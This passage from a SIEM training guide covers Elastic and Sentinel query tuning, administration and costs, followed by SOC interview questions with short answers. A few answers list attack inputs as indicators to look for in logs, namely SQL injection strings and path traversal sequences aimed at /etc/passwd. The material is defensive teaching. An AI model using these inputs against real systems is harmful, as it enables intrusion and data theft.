* **must/should** = scored (full-text relevance). Kibana puts KQL in filter context anyway.

### Elastic do's and don'ts

| Slow | Fast | Why |
|------|------|-----|
| `FROM *` / `logs-*` on everything | Specific index/data stream + a time filter first | Fewer shards to search |
| Leading wildcard `*admin` on `keyword` | `wildcard` field type, or exact `term` | Leading wildcards scan the term dictionary |
| Regex on `text` fields | `keyword` fields, `CIDR_MATCH`, structured fields parsed at ingest | Parse once, not every query |
| Runtime fields / `GROK` in every query | Ingest pipeline extraction | Runtime work at query time is costly |
| `terms` agg on `text` | Aggregate on `keyword` | `text` can't be aggregated (fielddata) |
| Huge `size` / deep pagination | `search_after` + PIT, or ES\|QL `STATS` | Avoid memory pressure |
| Many tiny shards | Shards of ~10–50 GB, ILM rollover | Every shard costs heap and threads |

**Profile a query:** add `"profile": true` to a `_search`, or use **Dev Tools → Search Profiler** (time per query component per shard). ES|QL: `POST _query?pretty` with `"profile": true`.

### Shards, replicas, and mappings

* An index is split into **primary shards** (set at creation) with **replicas** (copies on other nodes for high availability and read throughput).
* **Mapping explosion:** too many unique fields (> 1,000 by default, `index.mapping.total_fields.limit`) → use explicit mappings/ECS, `flattened` fields, or `dynamic: false`.
* **keyword vs text:** `keyword` = exact, sortable, aggregatable (IP strings, usernames, hosts). `text` = analysed for full-text search (messages). ECS often uses multi-fields (`message` text + `.keyword`).

### Pre-computed data

| Feature | Use |
|---------|-----|
| **Transforms** (pivot/latest) | Build entity-centric summary indices (bytes per host per day) |
| **Rollups** (deprecated in favour of downsampling) | — |
| **Downsampling** | Time-series data streams: keep hourly averages of old metrics |
| **Enrich policies** | Lookup at ingest time (asset criticality into each event) |

---

## 15.5 Elastic administration

### Data lifecycle (ILM) and data tiers

```json
PUT _ilm/policy/novatech-logs
{ "policy": { "phases": {
    "hot":    { "actions": { "rollover": { "max_primary_shard_size": "50gb", "max_age": "1d" } } },
    "warm":   { "min_age": "7d",   "actions": { "shrink": { "number_of_shards": 1 }, "forcemerge": { "max_num_segments": 1 } } },
    "cold":   { "min_age": "30d",  "actions": { "searchable_snapshot": { "snapshot_repository": "s3-repo" } } },
    "frozen": { "min_age": "90d",  "actions": { "searchable_snapshot": { "snapshot_repository": "s3-repo" } } },
    "delete": { "min_age": "180d", "actions": { "delete": {} } }
} } }
```

**Data tiers:** hot (fast SSD, indexing + recent search) → warm → cold (searchable snapshots, fewer replicas) → frozen (data mostly in object storage, cached on demand) → delete. Equivalent to Splunk hot/warm/cold/frozen buckets and Sentinel analytics → data lake/archive.

**Data streams** (`logs-system.auth-default`) are append-only aliases over hidden backing indices (`.ds-logs-...-000001`) that ILM rolls over automatically. Elastic Agent integrations write to data streams named `type-dataset-namespace`.

### Health and troubleshooting

| Need | API |
|------|-----|
| Cluster health (green/yellow/red) | `GET _cluster/health` |
| Nodes, heap, disk | `GET _cat/nodes?v&h=name,node.role,heap.percent,disk.used_percent,cpu` |
| Index sizes and doc counts | `GET _cat/indices/novatech-*?v&s=index` |
| Shards and why unassigned | `GET _cat/shards?v`, `GET _cluster/allocation/explain` |
| Is data arriving? | ES\|QL: `FROM logs-* \| STATS last = MAX(@timestamp) BY data_stream.dataset` |
| Ingest pipeline errors | `GET _nodes/stats/ingest`, the `error.message` field we set in `on_failure` |
| Fleet agents | **Fleet → Agents** (healthy/unhealthy/offline, policy version) |
| Slow queries | Slow log (`index.search.slowlog.threshold.query.warn: 5s`) |

**Yellow** = all primaries are assigned but some replicas are not (normal on a single-node lab). **Red** = at least one primary shard is missing, so data is unavailable.

### Security and access

* **Users, roles, API keys** (Stack Management → Security). Roles grant **index privileges** (`read` on `novatech-*`), **cluster privileges**, and **Kibana feature privileges** per **space**.
* **Document-level and field-level security** (hide events or fields per role, for example mask `user.name` for an external MSSP).
* **Spaces** separate Kibana objects (dashboards, rules) per team or customer.
* **Audit logging** (`xpack.security.audit.enabled: true`).
* Licensing: **Free/Basic** has core SIEM features (detections, timelines, cases). **Platinum/Enterprise** (or Elastic Cloud tiers / Serverless Security Complete) adds ML anomaly detection, some response actions, searchable snapshots, cross-cluster features, and more.

---

## 15.6 KQL (Sentinel / Log Analytics) performance

| Slow | Fast | Why |
|------|------|-----|
| No time filter | `where TimeGenerated > ago(1d)` **first** | Data is partitioned by time |
| `search "x"` / `union *` | Specific table + column filter | Scans every table and column |
| `contains "admin"` | `has "admin"` (whole term) | `has` uses the term index; `contains` scans substrings |
| `=~` / `in~` everywhere | Case-sensitive `==` / `in` when you know the case | Faster comparisons |
| `matches regex` early | Cheap `has`/`==` filters first, regex last | Regex is CPU-heavy |
| `extend` / `parse` before `where` | `where` on raw columns first, then parse | Parse fewer rows |
| `join` big tables | Filter + `summarize` both sides first. Put the **smaller table on the left** (default `innerunique` dedups the left). Use `lookup` for small dimension tables | Less data shuffled |
| `distinct` + `count` | `dcount()` (approximate, fast) | One pass |
| Calling `now()`/`ago()` in a loop | Compute once with `let` | Same value |

**Query stats:** in the Log Analytics query editor, open **Query details** (CPU time, data scanned, peak memory). On ADX: `.show queries` / the query **Stats** tab.

---

## 15.7 Sentinel administration and cost

### Cost model

* Sentinel and Log Analytics charge per **GB ingested** (pay-as-you-go or **commitment tiers** of 100 GB/day and up, with discounts). Sentinel is a charge **on top of** Log Analytics ingestion (unified pricing in newer offers).
* **Free data sources**: Azure Activity, Office 365 audit (Exchange/SharePoint/Teams), Microsoft Defender XDR **alerts/incidents**, Sentinel health, etc. (Raw Defender XDR event tables are not free.)
* **Table plans:**

| Plan | Cost | Query | Retention (interactive) | Use for |
|------|------|-------|------------------------|---------|
| **Analytics** | Highest | Full KQL, analytics rules | 90 days included (up to 2 years) | Security-relevant logs used by detections |
| **Basic** | Lower | Limited KQL, single table, pay per query | 30 days | High-volume verbose logs used for investigation |
| **Auxiliary / Data lake** | Lowest | Slower queries/jobs, summary rules | Long-term | Compliance, audit, rarely-queried logs |

* **Total retention** up to **12 years** (long-term retention/archive). Restore archived data or run **search jobs** to query it.
* Cut cost by **filtering in DCR transformations** (drop noisy events/columns before ingestion), choosing the right table plan, and using **summary rules** to aggregate verbose logs into small analytics tables.

```kql
// Which tables cost the most (billable GB in the last 30 days)?
Usage
| where TimeGenerated > ago(30d) and IsBillable == true
| summarize GB = sum(Quantity) / 1024 by DataType
| order by GB desc
```

### Health and troubleshooting

| Need | KQL / place |
|------|-------------|
| Is data arriving per table? | `union withsource=T * \| where TimeGenerated > ago(1d) \| summarize last = max(TimeGenerated), n = count() by T` |
| Agent (AMA) heartbeat | `Heartbeat \| summarize last = max(TimeGenerated) by Computer \| where last < ago(15m)` |
| Ingestion delay | `T \| extend delay = ingestion_time() - TimeGenerated \| summarize avg(delay), max(delay)` |
| Connector status | Sentinel → **Data connectors** page, `SentinelHealth` table (enable health monitoring) |
| Analytics rule failures | `SentinelHealth \| where SentinelResourceType == "Analytics Rule" and Status != "Success"` |
| Who did what (audit) | `SentinelAudit`, `AzureActivity`, `LAQueryLogs` (query auditing) |

### Access (Azure RBAC)

| Role | Can do |
|------|--------|
| **Microsoft Sentinel Reader** | View data, incidents, workbooks |
| **Microsoft Sentinel Responder** | Reader + manage incidents (assign, status, comment) |
| **Microsoft Sentinel Contributor** | Responder + create/edit analytics rules, workbooks, connectors |
| **Microsoft Sentinel Playbook Operator** | Run playbooks |
| **Logic App Contributor** | Create/edit playbooks |
| **Log Analytics Reader/Contributor** | Workspace-level data access |

**Table-level** and **resource-context** RBAC limit which tables or which Azure resources' logs a user can query. **Azure Lighthouse** lets an MSSP manage many customer workspaces from one tenant. **Workspace design:** one central workspace per region/tenant is the usual starting point. Split for data sovereignty, billing, or strict access separation.

---

## 15.8 Best practices checklist (all SIEMs)

| Area | Practice |
|------|----------|
| **Data** | Onboard by use case (what will you detect?), not "log everything". Normalise (CIM/ECS/ASIM). Timestamps in UTC. Sync clocks with NTP |
| **Coverage** | Map data sources and rules to MITRE ATT&CK (Splunk ES/SSE, Elastic coverage overview, Sentinel MITRE page). Close the gaps that matter |
| **Quality** | Monitor parsing errors, ingestion delay, silent sources ("no data for 1 h" alert) |
| **Detections** | Detection-as-code, peer review, test with attack simulation, track FP rates |
| **Retention** | Meet legal needs (CERT-In: 180 days in India, PCI DSS: 1 year with 3 months online, ISO 27001/RBI/SEBI rules as applicable) |
| **Security of the SIEM** | MFA, least-privilege roles, audit logging, protect forwarder/agent configs and API keys, separate admin accounts |
| **Cost** | Filter at the source/DCR, tier old data, summarise verbose logs |
| **People/process** | Runbooks per alert, shift handover notes, metrics (MTTD, MTTR, alerts per analyst, FP rate) |

### Remember it

```
Fast queries: time → index/table → filter early → exact matches → fewer columns → aggregate before join
Splunk:  streaming vs transforming, tstats + accelerated data models (CIM), Job Inspector, buckets hot→warm→cold→frozen, licence = GB/day
Elastic: filter context, keyword vs text, shards/replicas, ILM + data tiers, _cat APIs, green/yellow/red
Sentinel: TimeGenerated first, has > contains, small table left in joins, table plans (Analytics/Basic/Aux), Usage table, SentinelHealth, Azure RBAC roles
```


<div style="page-break-before: always"></div>

# Chapter 16 — Interview Q&A and Cheat Sheets

Part A has **160 interview questions** with short answers you can say out loud. Part B is the **Rosetta stone**: the same task in SPL, ES|QL, Kibana KQL/Lucene and Kusto KQL. Part C has one-page cheat sheets. Revise from this chapter the night before an interview.

> How to answer: **definition → why it matters → example from the NovaTech lab**. "I'd check for a 4624 from the same IP after the 4625s. In my lab, 198.51.100.77 had 120 SSH failures and then an Accepted password for `deploy`" beats any textbook answer.

---

# Part A: Interview questions

## A1. SOC and security basics (1–25)

1. **What is a SOC?** A team (people + process + technology) that monitors, detects, investigates and responds to security incidents 24/7.
2. **SOC tiers?** L1: triage alerts, basic investigation, escalate. L2: deep investigation, containment, incident response. L3: threat hunting, detection engineering, forensics, malware analysis. Plus SOC manager, and often CTI and red/purple teams.
3. **What is a SIEM?** Security Information and Event Management: collects logs from many sources, normalises and stores them, correlates them, alerts on threats, and supports investigation and compliance reporting.
4. **SIEM vs SOAR vs XDR vs EDR?** SIEM = central logs + detection. SOAR = automates response with playbooks. EDR = endpoint telemetry and response (isolate host). XDR = vendor-integrated detection across endpoint, email, identity and cloud. A SIEM ingests from all of them.
5. **Event vs alert vs incident?** Event = any logged occurrence. Alert = an event or pattern a rule flagged. Incident = confirmed (or likely) security breach that needs response.
6. **True/false positive/negative?** TP = real attack alerted. FP = alert on benign activity. FN = missed attack. TN = no attack, no alert. A "benign true positive" is correct logic on allowed activity.
7. **CIA triad?** Confidentiality, Integrity, Availability.
8. **Vulnerability, threat, risk?** Vulnerability = weakness. Threat = something that can exploit it. Risk = likelihood × impact.
9. **IOC vs IOA?** IOC = artefact of compromise (IP, hash, domain). IOA = behaviour showing attack intent (Office spawning PowerShell). IOAs survive attacker infrastructure changes.
10. **Pyramid of Pain?** Hashes (trivial for attackers to change) → IPs → domains → network/host artefacts → tools → TTPs (hardest to change). Detect high on the pyramid.
11. **MITRE ATT&CK?** A knowledge base of adversary tactics (the why: Initial Access, Execution, Persistence, Privilege Escalation, Defense Evasion, Credential Access, Discovery, Lateral Movement, Collection, C2, Exfiltration, Impact, plus Reconnaissance and Resource Development) and techniques (the how, for example T1059.001 PowerShell).
12. **Cyber Kill Chain?** Lockheed Martin: Recon, Weaponisation, Delivery, Exploitation, Installation, C2, Actions on Objectives.
13. **Incident response lifecycle?** NIST SP 800-61: Preparation → Detection & Analysis → Containment, Eradication & Recovery → Post-incident activity. (SANS: PICERL, 6 steps.)
14. **What is threat hunting?** Proactive, hypothesis-driven searching for threats that evaded detections ("Are any hosts beaconing?").
15. **MTTD/MTTR?** Mean time to detect / to respond (or recover). Key SOC metrics.
16. **What is a playbook/runbook?** Step-by-step procedure for handling a type of alert (manual) or an automated workflow (SOAR).
17. **Lateral movement?** Moving from one compromised host to others (PsExec, RDP, WMI, pass-the-hash).
18. **Privilege escalation?** Gaining higher rights (user → admin/root), for example via sudo misconfig or stolen admin credentials.
19. **Persistence examples?** Run keys, scheduled tasks, services, new accounts, cron jobs, SSH authorized_keys, web shells.
20. **What is C2 beaconing?** Malware calls home at regular intervals for commands. Detect it by low-variance time gaps to the same destination.
21. **Data exfiltration signs?** Large outbound bytes, unusual destinations/times, archives created before upload, DNS tunnelling.
22. **Phishing indicators?** Spoofed sender, lookalike domain, urgency, macro attachments, links to credential pages. In logs: Office → script interpreter.
23. **Password spray vs brute force vs credential stuffing?** Spray = one/few passwords across many users. Brute force = many passwords for one user. Stuffing = leaked username/password pairs from other breaches.
24. **What is defence in depth?** Multiple layers of controls, so one failure is not a breach.
25. **What is zero trust?** Never trust, always verify: authenticate and authorise every request based on identity, device and context, regardless of network location.

## A2. Logs and data sources (26–55)

26. **Most important Windows Security event IDs?** 4624 logon success, 4625 failure, 4634/4647 logoff, 4648 explicit credentials, 4672 special privileges, 4688 process creation, 4697/7045 service installed, 4698 scheduled task created, 4719 audit policy changed, 4720 user created, 4722 enabled, 4724/4723 password reset/change, 4725 disabled, 4726 deleted, 4728/4732/4756 added to global/local/universal group, 4740 locked out, 4768/4769/4771 Kerberos TGT/service ticket/pre-auth failure, 4776 NTLM validation, 1102 log cleared.
27. **Logon types?** 2 interactive, 3 network (SMB, PsExec), 4 batch (scheduled tasks), 5 service, 7 unlock, 8 network clear-text, 9 new credentials (runas /netonly), 10 RemoteInteractive (RDP), 11 cached interactive.
28. **4625 status codes?** 0xC000006A wrong password, 0xC0000064 user doesn't exist, 0xC0000234 locked out, 0xC0000072 disabled, 0xC000006F outside logon hours, 0xC0000071 password expired.
29. **What does 4648 tell you?** A process used explicit credentials (runas, PsExec `-u`), often lateral movement.
30. **Why 4672 after 4624?** The logged-on account has admin-level privileges. Good for tracking privileged logons.
31. **Sysmon? Key IDs?** Free Microsoft tool for detailed endpoint logging. 1 process create (with hashes, parent), 3 network connection, 7 image loaded, 8 CreateRemoteThread, 10 process access (LSASS), 11 file create, 12/13/14 registry, 15 file stream, 22 DNS query, 23/26 file delete.
32. **Why is 4688 without command line weak?** You see `powershell.exe` but not `-enc ...`. Enable "Include command line in process creation events" by GPO.
33. **Important Linux logs?** `/var/log/auth.log` (Debian/Ubuntu) or `/var/log/secure` (RHEL): SSH, sudo, su, useradd. `/var/log/syslog`/`messages`, `auditd` (`/var/log/audit/audit.log`), journald, web server logs, bash history (unreliable).
34. **SSH brute force signs in auth.log?** Many `Failed password`/`Invalid user` from one IP, then `Accepted password`.
35. **What is auditd?** The Linux kernel auditing framework: rules for syscalls, file access (`-w /etc/shadow -p wa`), and command execution (execve).
36. **Web log fields?** Client IP, time, method, URL, status, bytes, referrer, user agent.
37. **HTTP status codes to know?** 200 OK, 301/302 redirect, 400 bad request, 401 unauthorised, 403 forbidden, 404 not found, 500 server error, 503 unavailable.
38. **How do you spot SQL injection in web logs?** `' OR 1=1`, `UNION SELECT`, `SLEEP(`, encoded quotes (`%27`), sqlmap user agent, bursts of 500 errors.
39. **Path traversal?** `../` sequences (also encoded as `%2e%2e%2f`) to read files outside the web root, for example `/etc/passwd`.
40. **Firewall log fields?** Time, action (allow/deny), src/dst IP and port, protocol, bytes, rule name, NAT, application.
41. **Port scan detection?** One source, many distinct destination ports (vertical) or many hosts on one port (horizontal), mostly denied, in a short time.
42. **What does DNS logging show?** Which hosts resolved which domains. Shows C2 domains, DGAs, tunnelling, phishing domains.
43. **DNS tunnelling signs?** Many unique, long, random sub-domains under one domain. TXT/NULL record types. High query volume from one host.
44. **DGA?** Domain Generation Algorithm: malware generates many random domains. You see many NXDOMAIN responses with high-entropy names.
45. **Entra ID (Azure AD) sign-in log fields?** UserPrincipalName, IPAddress, location, ResultType (0 = success, 50126 bad password, 50053 locked, 50074/50076 MFA required), AppDisplayName, ClientAppUsed, ConditionalAccessStatus, device details.
46. **Impossible travel?** Two logins whose distance/time needs an impossible speed (Bengaluru → Amsterdam in 53 min ≈ 8,660 km/h). Rule out VPNs and mobile networks.
47. **Cloud audit logs?** Azure Activity / Entra Audit, AWS CloudTrail, GCP Cloud Audit Logs, Microsoft 365 Unified Audit Log.
48. **Syslog facilities and severities?** Facilities: auth, authpriv, kern, daemon, local0–7 ... Severity 0 emerg → 7 debug. RFC 3164 (old) vs RFC 5424 (structured).
49. **CEF?** Common Event Format: `CEF:Version|Vendor|Product|Version|SignatureID|Name|Severity|key=value...` over syslog. Sentinel maps it into `CommonSecurityLog`.
50. **Why normalise logs?** So one query/rule works across vendors (CIM, ECS, ASIM).
51. **Why UTC and NTP?** Correlation across sources needs one accurate clock. IST = UTC + 5:30.
52. **Agent vs agentless collection?** Agents (UF, Elastic Agent, AMA) read local logs and buffer/forward reliably. Agentless = syslog, API pulls, WEF. Agents give more data and control. Agentless is easier to deploy.
53. **What is WEF?** Windows Event Forwarding: built-in push of events from clients to a collector server, then one agent forwards them to the SIEM.
54. **Log retention in India?** CERT-In 2022 directions: 180 days, stored in India, and incident reporting within 6 hours.
55. **What logs would you onboard first?** Identity (AD, Entra), endpoint (EDR/Sysmon/4688), firewall/proxy/DNS, email, cloud audit, critical servers. Then apps.

## A3. Splunk (56–95)

56. **Splunk components?** Forwarder (UF/HF), indexer, search head, deployment server, cluster manager, search head cluster deployer, license manager, Monitoring Console.
57. **UF vs HF?** UF = lightweight, no parsing (except structured data), just forwards. HF = full Splunk instance that can parse, filter, route, mask, and run add-ons/APIs.
58. **Data pipeline phases?** Input → Parsing (line breaking, timestamp, host/source/sourcetype, transforms) → Indexing (write raw + tsidx) → Search.
59. **What are index, source, sourcetype, host?** Index = storage container. Source = file/stream path. Sourcetype = data format (tells Splunk how to parse). Host = origin device. All four are default indexed fields.
60. **Buckets?** Hot (being written) → warm → cold → frozen (deleted/archived) → thawed (restored). Controlled by `indexes.conf`.
61. **What is tsidx?** Time-series index files: the term lexicon pointing to raw data. `tstats` reads them directly.
62. **Index-time vs search-time extraction?** Index time = fixed at ingest (default fields, `INDEXED_EXTRACTIONS`, `TRANSFORMS`). Search time = flexible (`EXTRACT`, `REPORT`, `KV_MODE`, `rex`). Best practice: search time, except for performance-critical cases.
63. **props.conf vs transforms.conf?** props = settings per sourcetype/source/host (line breaking, timestamps, extractions, aliases, calc fields). transforms = reusable regex/lookup definitions that props references.
64. **inputs.conf / outputs.conf?** inputs = what to collect (monitor, tcp/udp, scripts). outputs = where the forwarder sends (indexer list, load balancing, indexer acknowledgement).
65. **Configuration precedence?** System local → app local → app default → system default (in global context). `btool --debug` shows the winner.
66. **Deployment server?** Pushes apps/config to forwarders grouped by server classes.
67. **Indexer clustering?** Replication factor (copies of raw data) and search factor (searchable copies). The cluster manager coordinates. Multi-site for DR.
68. **Search head clustering?** 3+ search heads with a captain, sharing knowledge objects and scheduled searches. The deployer pushes apps.
69. **SPL search modes?** Fast (minimal fields), Smart (default), Verbose (all fields + events).
70. **stats vs eventstats vs streamstats?** stats = aggregate, original events gone. eventstats = adds the aggregate to every event. streamstats = running/cumulative values in event order (gaps, running totals).
71. **stats vs chart vs timechart?** stats = any BY fields, a table. chart = 2D (row BY column) for charts. timechart = `_time` on the X axis with a span.
72. **top vs rare?** Most/least common values, with count and percent.
73. **eval vs where?** eval creates/changes fields. where filters with eval expressions (compare two fields, functions). `search` can't compare fields.
74. **rex vs regex vs erex?** rex extracts fields (named groups) or does sed replacement. regex filters events by a pattern. erex generates a regex from examples.
75. **transaction vs stats?** transaction groups events into sessions (maxspan, maxpause, startswith/endswith) but is slow and memory-hungry. Prefer stats with min/max time and values.
76. **lookup / inputlookup / outputlookup?** lookup enriches events from a CSV/KV store. inputlookup reads a lookup as results. outputlookup writes results to a lookup.
77. **Subsearch?** `[ search ... | fields x ]` runs first and returns `x=a OR x=b ...` to the outer search. Limits: 10,000 results / 60 s by default.
78. **join vs append vs appendcols vs union?** join = combine rows on a field (subsearch limits). append = add the results of another search below. appendcols = add columns side by side. union = combine datasets (can run in parallel).
79. **dedup vs stats?** dedup keeps the first event per value (sorted by time desc by default). stats counts/aggregates.
80. **fillnull, coalesce, mvexpand, mvjoin, spath, xmlkv?** Null → value; first non-null; one row per multivalue; multivalue → string; JSON path extraction; XML key-value.
81. **tstats?** Fast statistics on indexed fields / accelerated data models. Doesn't read raw events.
82. **Data model and CIM?** CIM = common field names (src, dest, user, action) and tags. Data models = CIM-structured datasets. Acceleration builds summaries for tstats. ES depends on them.
83. **Macro vs saved search vs event type vs tag?** Macro = reusable SPL snippet with args (`` `win_fail(4625)` ``). Saved search = stored search/report/alert. Event type = named search that categorises events. Tag = label on field=value pairs (used by CIM).
84. **Field alias vs calculated field?** Alias = another name for a field (`IpAddress AS src`). Calculated field = eval at search time (`EVAL-action = ...`).
85. **Knowledge objects?** Fields, extractions, lookups, event types, tags, macros, saved searches, data models, workflow actions.
86. **Alert types?** Scheduled (cron) or real-time. Trigger per result or once. Throttling. Actions: email, webhook, script, log event, ES notable/finding, SOAR.
87. **What is Splunk ES?** Enterprise Security, the premium SIEM app: detections (correlation searches), findings (notables), Mission Control/Incident Review, RBA, asset & identity framework, threat intel framework, and ESCU content.
88. **Risk-based alerting?** Detections add risk scores to users/hosts instead of paging. A risk incident rule alerts when the total score crosses a threshold. Fewer, higher-fidelity alerts.
89. **What is ITSI/UBA/SOAR?** ITSI = IT service monitoring. UBA = ML-based user behaviour analytics. SOAR = automation and orchestration playbooks.
90. **How do you onboard a new log source?** Identify the format → pick/install the add-on (TA) → configure inputs on the UF → props/transforms (timestamps, line breaking, sourcetype) → test in a dev index → CIM compliance → move to production → build use cases.
91. **Data not showing up?** Check: forwarder running and connected (`splunk list forward-server`), inputs (`btool inputs`), permissions on the file, index exists, time parsing (events in the future/past), `index=_internal` errors, licence.
92. **Why is my search slow?** All-time range, `index=*`, leading wildcards, transaction/join, verbose mode, field extraction on huge data. Use the Job Inspector.
93. **Licence?** GB/day of raw ingest. Warnings, then possible search restrictions, but indexing continues.
94. **What is `_internal`, `_audit`?** Splunk's own logs (splunkd, metrics, license usage) and user activity audit.
95. **SPL to find failed logons followed by success?** `index=windows EventID IN (4625,4624) | stats count(eval(EventID=4625)) AS fail count(eval(EventID=4624)) AS ok BY src user | where fail>=10 AND ok>0`.

## A4. Elastic (96–125)

96. **Elastic Stack components?** Elasticsearch (store/search), Kibana (UI, Security app), Beats/Elastic Agent (collect), Logstash (process), Fleet Server (manage agents), APM.
97. **Cluster, node, index, shard, replica?** Cluster = all nodes. Node roles: master, data (hot/warm/cold/frozen), ingest, ML, coordinating. Index = collection of docs. Shard = Lucene index piece. Replica = copy of a primary shard.
98. **Inverted index?** Term → list of documents containing it. It makes full-text search fast.
99. **Document and mapping?** Document = JSON record. Mapping = field types (keyword, text, ip, date, long, geo_point...). Dynamic mapping guesses types; explicit is better.
100. **keyword vs text?** keyword = exact value (aggregate, sort, term queries). text = analysed into tokens for full-text search.
101. **What is ECS?** Elastic Common Schema: standard field names (`source.ip`, `user.name`, `event.code`, `process.command_line`, `event.category`, `event.outcome`).
102. **Elastic Agent vs Beats?** Agent = single unified agent, centrally managed by Fleet with integrations (and Elastic Defend EDR). Beats = separate shippers (Filebeat, Winlogbeat, Packetbeat, Auditbeat, Metricbeat).
103. **Fleet?** Central management of agents through agent policies and integrations.
104. **Logstash vs ingest pipelines?** Logstash = external, heavy ETL with many inputs/outputs and persistent queues. Ingest pipelines = processors inside Elasticsearch (grok, dissect, date, geoip, enrich...). Simpler.
105. **Grok vs dissect?** Grok = regex patterns (flexible, slower). Dissect = fixed delimiters (fast).
106. **Index template, component template, ILM, data stream?** Template = settings/mappings applied to matching new indices. ILM = rollover and phase transitions. Data stream = append-only alias over rolling backing indices.
107. **Hot-warm-cold-frozen?** Data tiers on hardware matched to age. Cold/frozen use searchable snapshots.
108. **Cluster health colours?** Green = all shards assigned. Yellow = replicas unassigned. Red = a primary is unassigned.
109. **Query languages in Kibana?** KQL (Kibana Query Language, filters), Lucene (regex, fuzzy, ranges), EQL (sequences), ES|QL (piped, aggregations), plus Query DSL (JSON API).
110. **KQL vs Lucene?** KQL: `field : value`, `and/or/not`, wildcards, nested support, no regex. Lucene: `field:value`, `AND/OR/NOT`, `/regex/`, `~` fuzzy, `[a TO b]` ranges.
111. **What is EQL used for?** Event sequences (`sequence by host.name [process where ...] [network where ...]`), process ancestry, `until`, `maxspan`, sample.
112. **ES|QL basics?** `FROM index | WHERE | EVAL | STATS ... BY | SORT | KEEP | LIMIT`. `DISSECT`/`GROK` for parsing. `ENRICH`/`LOOKUP JOIN` for enrichment.
113. **Query context vs filter context?** Query = scored relevance. Filter = yes/no, cached, faster. SIEM queries should use filter.
114. **Aggregations?** Bucket (terms, date_histogram, range, filters), metric (avg, sum, cardinality, percentiles), pipeline (derivative, moving average).
115. **cardinality accuracy?** Approximate (HyperLogLog++), exact up to the precision threshold (3,000 by default, max 40,000).
116. **Detection rule types?** Custom query, threshold, EQL, ES|QL, indicator match, new terms, machine learning.
117. **Alerts index?** Alerts are written to `.alerts-security.alerts-<space>` with `kibana.alert.*` fields.
118. **Timeline?** Investigation workspace: query events, pin, add notes, attach to cases.
119. **Exceptions?** Conditions that stop a rule from alerting on known-good activity (rule-level or shared exception lists).
120. **Elastic Defend?** EDR integration in Elastic Agent: malware/ransomware prevention, behaviour protection, response actions (isolate, kill process).
121. **Enrich processor vs LOOKUP JOIN?** Enrich = add data at ingest (from an enrich policy). LOOKUP JOIN = join at query time with a `lookup`-mode index.
122. **Snapshot and restore?** Backups to repositories (S3, Azure, GCS, file system). The basis of searchable snapshots.
123. **Data views (index patterns)?** Kibana objects that define which indices to query and the time field.
124. **Common Elastic troubleshooting?** `_cluster/health`, `_cat/indices`, `_cat/shards`, allocation explain, ingest pipeline `_simulate`, Fleet agent status, mapping conflicts.
125. **Elastic query: failed SSH per IP?** ES|QL: `FROM novatech-linux | WHERE event.outcome == "failure" | STATS c = COUNT(*) BY source.ip | SORT c DESC`.

## A5. Microsoft Sentinel and KQL (126–155)

126. **What is Sentinel?** Microsoft's cloud-native SIEM + SOAR, built on a Log Analytics workspace. Now also part of the Defender portal (unified SecOps).
127. **Components?** Data connectors, Log Analytics workspace (tables), analytics rules, incidents, workbooks, hunting, notebooks, watchlists, threat intelligence, UEBA, automation rules + playbooks (Logic Apps), Content hub.
128. **Workspace?** The Log Analytics container where tables live. Sentinel is enabled on top of it.
129. **Connector types?** Service-to-service (Entra ID, M365, Defender), AMA agent with DCR (Windows/Linux, syslog/CEF), Logs Ingestion API (custom), Codeless Connector Framework (API polling), Azure Functions.
130. **AMA and DCR?** Azure Monitor Agent collects data; a Data Collection Rule defines what to collect, transformations (KQL), and the destination table.
131. **Key tables?** SecurityEvent, Event, Syslog, CommonSecurityLog, SigninLogs, AuditLogs, AzureActivity, OfficeActivity, DeviceProcessEvents (Defender XDR), SecurityAlert, SecurityIncident, ThreatIntelIndicators, Heartbeat, `*_CL` custom tables.
132. **Analytics rule types?** Scheduled, NRT, Microsoft security (create incidents from Defender alerts), anomaly (ML), Fusion (multistage attack correlation), threat intelligence.
133. **Entity mapping?** Mapping query columns to entities (Account, Host, IP, URL, File, Process...), used for the investigation graph, UEBA, grouping and automation.
134. **Alert grouping?** Group alerts into one incident when entities match within a time window.
135. **Automation rule vs playbook?** Automation rule = lightweight triage logic (assign, tag, change severity, close, run a playbook). Playbook = Logic App workflow with connectors (block IP, disable user, post to Teams).
136. **Watchlist?** Uploaded CSV used in queries with `_GetWatchlist('name')` (VIP users, allow-lists, assets).
137. **UEBA?** User and Entity Behaviour Analytics: baselines and anomalies (`BehaviorAnalytics`, `IdentityInfo` tables) and entity pages.
138. **Workbook?** Azure Monitor dashboard with KQL-powered visualisations and parameters.
139. **Hunting?** Hunting queries (MITRE-mapped), livestream, bookmarks, notebooks, hunts.
140. **Table plans and cost?** Analytics (full features), Basic (cheaper, limited queries, 30 days), Auxiliary/data lake (cheapest, long-term). Pay per GB ingested; commitment tiers.
141. **KQL order of operations?** Table → `where` (time first) → `extend`/`parse` → `summarize` → `project` → `order`/`top`/`take`.
142. **has vs contains vs ==?** `has` = whole term (indexed, fast). `contains` = substring (slow). `==` = exact, case-sensitive. `=~` = case-insensitive equal.
143. **summarize functions?** count(), dcount(), countif(), sum(), avg(), min/max(), arg_max(), make_set(), make_list(), percentile(), stdev(); `bin(TimeGenerated, 1h)` for time buckets.
144. **project vs extend vs project-away?** project = keep/rename columns. extend = add calculated columns. project-away = drop columns.
145. **parse vs extract vs parse_json?** parse = pattern-based extraction (`parse X with * "from " IP " port" *`). extract = one regex group. parse_json/todynamic = JSON → dynamic.
146. **join kinds?** innerunique (default: dedups the left), inner, leftouter, rightouter, fullouter, leftanti, leftsemi, rightanti, rightsemi.
147. **union vs join?** union stacks rows from tables. join matches rows on keys.
148. **mv-expand / make_set?** mv-expand = array → rows. make_set = rows → unique array.
149. **let?** Defines variables, sub-queries and functions to reuse.
150. **Time functions?** `ago(1h)`, `now()`, `bin()`, `startofday()`, `datetime_diff()`, `format_datetime()`, `between`, `todatetime()`.
151. **render?** Charts: timechart, columnchart, barchart, piechart, areachart, scatterchart.
152. **Detect beaconing in KQL?** Sort by source/destination/time, `prev()` to compute gaps, then `summarize avg/stdev` of gaps, and low jitter (stdev/avg) = beacon.
153. **externaldata / materialize / evaluate?** externaldata = read a file from a URL/blob. materialize = cache a sub-query reused several times. evaluate = plugins (bag_unpack, autocluster, basket).
154. **Defender XDR vs Sentinel?** XDR = Microsoft's endpoint/identity/email/cloud-app detection with Advanced Hunting (KQL). Sentinel = SIEM for all sources including non-Microsoft. Unified in the Defender portal.
155. **KQL: failed logons per IP and user count?** `SecurityEvent | where TimeGenerated > ago(1d) and EventID == 4625 | summarize Fails = count(), Users = dcount(TargetUserName) by IpAddress | order by Fails desc`.

## A6. Scenario questions (156–160)

